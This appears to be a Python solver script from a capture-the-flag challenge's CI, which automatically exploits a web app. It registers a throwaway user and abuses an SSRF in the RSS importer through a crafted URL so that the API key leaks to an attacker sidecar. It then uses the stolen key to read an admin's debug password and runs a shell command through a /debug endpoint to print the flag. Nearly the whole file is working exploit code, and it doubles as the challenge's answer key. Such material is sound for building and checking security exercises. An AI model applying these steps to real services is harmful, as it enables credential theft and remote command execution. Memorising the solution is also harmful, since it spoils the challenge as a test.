#!/usr/bin/env python3
# CI solver. Mirrors the intended solve but reads the leaked API key from the
# `attacker` sidecar instead of an external requestbin:
#   1. register + log in a throwaway user;
#   2. SSRF the RSS importer at http://localhost:31337@attacker:8000/ so the
#      API-key-attaching adapter leaks X-API-KEY to the sidecar;
#   3. use the key to read admin's posts (the debug password);
#   4. POST /debug to run ./submitter, which prints the flag.
import secrets
import sys
import time

import requests

target = sys.argv[1] if len(sys.argv) > 1 else "http://target:31337"
attacker = "http://attacker:8000"

s = requests.Session()
creds = {"username": secrets.token_hex(8), "password": "pw", "password2": "pw"}
s.post(target + "/register", data=creds)
s.post(target + "/login", data=creds)

api_key = ""
for _ in range(10):
    s.post(target + "/import", data={"url": "http://localhost:31337@attacker:8000/feed"})
    api_key = requests.get(attacker + "/collect", timeout=10).text.strip()
    if api_key:
        break
    time.sleep(1)
assert api_key, "did not leak API key via SSRF"

r = s.get(target + "/api/users/1/posts", headers={"x-api-key": api_key})
debug_password = r.json()["posts"][0]["body"].split(": ")[-1]

r = s.post(target + "/debug", data={"debug_password": debug_password, "command": "echo $(./submitter 0)"})
print(r.text)
